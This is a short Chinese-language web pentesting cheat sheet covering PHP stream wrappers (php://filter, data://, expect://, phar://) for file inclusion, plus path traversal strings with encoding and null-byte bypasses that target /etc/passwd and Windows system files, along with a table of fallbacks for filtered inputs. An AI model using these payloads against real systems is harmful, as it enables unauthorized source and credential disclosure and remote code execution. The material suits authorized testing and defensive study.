# 伪协议与包装器

## PHP

| 包装器 | 用途 | 前提 |
| --- | --- | --- |
| `php://filter` | 读源码/编码 | 默认可用 |
| `php://input` | 读请求体 | 允许 |
| `data://` | 内联执行 | `allow_url_include=On` |
| `expect://` | 命令执行 | 扩展安装 |
| `phar://` | 触发反序列化 | 可上传 phar |
| `zip://` | 读压缩包内文件 | 可上传 zip |
| `file://` | 本地文件 | 默认 |
| `http://` / `ftp://` | RFI | `allow_url_include=On` |

```text
php://filter/convert.base64-encode/resource=index.php
php://filter/read=string.rot13/resource=index.php
php://filter/convert.iconv.utf-8.utf-16/resource=index.php
php://filter/zlib.deflate/resource=index.php
```

`php://filter` 链可用于绕过关键字过滤（iconv 链），也是读源码的标准手法。

## 其他语言

| 语言/环境 | 包装器 |
| --- | --- |
| Java | `jar:`、`netdoc:`、`file:`、`http:` |
| Python | 无通用包装器；模板/反序列化另算 |
| Node | 依赖库；`file:` URL 在部分 API 可用 |
| .NET | `file:`、`http:`（视配置） |

## 路径技巧

```text
../../../../etc/passwd
....//....//etc/passwd
..%2f..%2f..%2fetc%2fpasswd
%252e%252e%252f
/etc/passwd%00.png          # 旧版截断
file:///etc/passwd
```

Windows：

```text
..\..\..\windows\win.ini
C:\windows\win.ini
\\?\C:\windows\win.ini
```

## 判定

- 读到内容且可解释（配置/源码/密钥）
- 源码读取要 base64 解码后确认不是错误页
- 包含执行要有回连或命令输出

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| `php://` 被禁 | 试 `data://`/`phar://`/日志包含 |
| 长度限制 | 分段读、`filter` 链、读小文件 |
| 路径被规范化 | 双重编码、混合分隔符、绝对路径 |
| 无读权限 | 换目标文件（应用配置、临时目录、`/proc/self`） |
